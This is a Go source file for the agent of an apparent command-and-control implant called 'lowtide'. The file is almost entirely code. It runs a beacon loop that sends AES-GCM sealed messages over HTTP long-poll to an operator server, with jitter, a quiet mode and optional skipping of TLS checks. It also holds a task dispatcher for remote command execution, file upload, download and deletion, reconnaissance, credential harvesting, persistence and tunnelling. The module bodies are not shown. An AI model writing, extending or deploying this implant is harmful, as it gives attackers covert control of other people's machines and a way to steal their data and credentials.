// Package agent implements the lowtide implant: a single goroutine polls the
// server with an AES-GCM sealed beacon over HTTP long-poll, dispatches tasks
// concurrently, and returns results on the next poll.
package agent

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"log"
	mrand "math/rand/v2"
	"net/http"
	"os"
	"runtime"
	"strings"
	"sync"
	"time"

	"github.com/mrofcodyx/lowtide/internal/proto"
)

type Config struct {
	Server   string
	Key      proto.Key
	ID       string
	Wait     time.Duration
	Jitter   float64
	Quiet    bool
	Insecure bool
}

type Agent struct {
	cfg    Config
	id     string
	client *http.Client
	logger *log.Logger
	resCh  chan proto.Result
	waitMu sync.RWMutex
	wait   time.Duration
}

func New(cfg Config) (*Agent, error) {
	cfg.Server = strings.TrimRight(cfg.Server, "/")
	if cfg.Server == "" {
		return nil, fmt.Errorf("empty server URL")
	}
	if cfg.Wait <= 0 {
		cfg.Wait = 20 * time.Second
	}
	if cfg.Wait > 60*time.Second {
		cfg.Wait = 60 * time.Second
	}
	if cfg.Jitter < 0 {
		cfg.Jitter = 0
	}
	if cfg.Jitter > 1 {
		cfg.Jitter = 1
	}
	id := cfg.ID
	if id == "" {
		host, _ := os.Hostname()
		if host == "" {
			host = "host"
		}
		b := make([]byte, 2)
		rand.Read(b)
		id = host + "-" + hex.EncodeToString(b)
	}
	logger := log.New(os.Stderr, "agent: ", log.LstdFlags)
	if cfg.Quiet {
		logger = log.New(io.Discard, "", 0)
	}
	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		MaxIdleConns:        8,
		IdleConnTimeout:     90 * time.Second,
		TLSHandshakeTimeout: 10 * time.Second,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: cfg.Insecure},
	}
	return &Agent{
		cfg:    cfg,
		id:     id,
		client: &http.Client{Transport: tr},
		logger: logger,
		resCh:  make(chan proto.Result, 256),
		wait:   cfg.Wait,
	}, nil
}

func (a *Agent) ID() string { return a.id }

func (a *Agent) logf(format string, args ...any) {
	a.logger.Printf(format, args...)
}

func (a *Agent) waitDur() time.Duration {
	a.waitMu.RLock()
	defer a.waitMu.RUnlock()
	return a.wait
}

func (a *Agent) setWait(d time.Duration) {
	a.waitMu.Lock()
	if d >= time.Second && d <= 60*time.Second {
		a.wait = d
	}
	a.waitMu.Unlock()
}

func (a *Agent) drain() []proto.Result {
	var out []proto.Result
	for {
		select {
		case r := <-a.resCh:
			out = append(out, r)
		default:
			return out
		}
	}
}

// Run is the agent main loop. It returns nil after a kill task.
func (a *Agent) Run() error {
	a.logf("id=%s server=%s", a.id, a.cfg.Server)
	for {
		results := a.drain()
		req := proto.BeaconReq{Beacon: a.beaconInfo(), Results: results, Wait: a.waitDur().String()}
		var resp proto.BeaconResp
		if err := a.beaconCall(req, &resp); err != nil {
			a.logf("beacon: %v", err)
			time.Sleep(2 * time.Second)
			continue
		}
		for _, t := range resp.Tasks {
			if t.Type == "kill" {
				final := append(a.drain(), proto.Result{TaskID: t.ID, OK: true, Stdout: "agent exiting\n"})
				ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
				var ack proto.BeaconResp
				_ = a.request(ctx, "/v1/agent/beacon", proto.BeaconReq{Beacon: a.beaconInfo(), Results: final, Wait: "1ms"}, &ack)
				cancel()
				a.logf("killed")
				return nil
			}
			go a.runTask(t)
		}
		a.pause(len(resp.Tasks) > 0)
	}
}

func (a *Agent) pause(busy bool) {
	base := 60 * time.Millisecond
	if busy {
		base = 20 * time.Millisecond
	}
	extra := time.Duration(mrand.Float64() * a.cfg.Jitter * float64(400*time.Millisecond))
	time.Sleep(base + extra)
}

func (a *Agent) runTask(t proto.Task) {
	a.logf("task %s type=%s", t.ID, t.Type)
	res := a.handle(t)
	if res == nil {
		return
	}
	res.TaskID = t.ID
	a.resCh <- *res
	a.logf("done %s ok=%v", t.ID, res.OK)
}

func (a *Agent) handle(t proto.Task) *proto.Result {
	switch t.Type {
	case "exec":
		return a.modExec(t.Args)
	case "sysinfo":
		return a.modSysinfo()
	case "ps":
		return a.modPS()
	case "ls":
		return a.modLs(t.Args)
	case "cat":
		return a.modCat(t.Args)
	case "get":
		return a.modGet(t.Args)
	case "put":
		return a.modPut(t.Args)
	case "rm":
		return a.modRm(t.Args)
	case "recon":
		return a.modRecon()
	case "creds":
		return a.modCreds()
	case "persist":
		return a.modPersist(t.Args)
	case "tunnel_open":
		a.startTunnel(t.Args)
		return nil
	case "sleep":
		d, err := time.ParseDuration(proto.ArgString(t.Args, "duration"))
		if err != nil {
			return &proto.Result{OK: false, Error: "sleep: " + err.Error()}
		}
		a.setWait(d)
		return &proto.Result{OK: true, Stdout: fmt.Sprintf("beacon wait set to %s\n", d)}
	case "kill":
		return &proto.Result{OK: true, Stdout: "agent exiting\n"}
	default:
		return &proto.Result{OK: false, Error: "unknown task type " + t.Type}
	}
}

func (a *Agent) beaconInfo() proto.Beacon {
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = "?"
	}
	return proto.Beacon{
		AgentID:  a.id,
		Hostname: host,
		User:     user,
		UID:      os.Getuid(),
		OS:       runtime.GOOS,
		Arch:     runtime.GOARCH,
		Kernel:   kernelRelease(),
		PID:      os.Getpid(),
		PPID:     os.Getppid(),
		Sleep:    a.waitDur().String(),
	}
}

// request seals req under "a2s", POSTs it, and opens the "s2a" reply into resp.
func (a *Agent) request(ctx context.Context, path string, req any, resp any) error {
	body, err := proto.Seal(a.cfg.Key, "a2s", req)
	if err != nil {
		return err
	}
	r, err := http.NewRequestWithContext(ctx, http.MethodPost, a.cfg.Server+path, bytes.NewReader(body))
	if err != nil {
		return err
	}
	r.Header.Set("Content-Type", "application/json")
	res, err := a.client.Do(r)
	if err != nil {
		return err
	}
	defer res.Body.Close()
	data, err := io.ReadAll(io.LimitReader(res.Body, 128<<20))
	if err != nil {
		return err
	}
	if res.StatusCode != http.StatusOK {
		return fmt.Errorf("http %d %s", res.StatusCode, strings.TrimSpace(string(data)))
	}
	if resp == nil {
		return nil
	}
	return proto.Open(a.cfg.Key, "s2a", data, resp)
}

func (a *Agent) beaconCall(req proto.BeaconReq, resp *proto.BeaconResp) error {
	ctx, cancel := context.WithTimeout(context.Background(), a.waitDur()+15*time.Second)
	defer cancel()
	return a.request(ctx, "/v1/agent/beacon", req, resp)
}
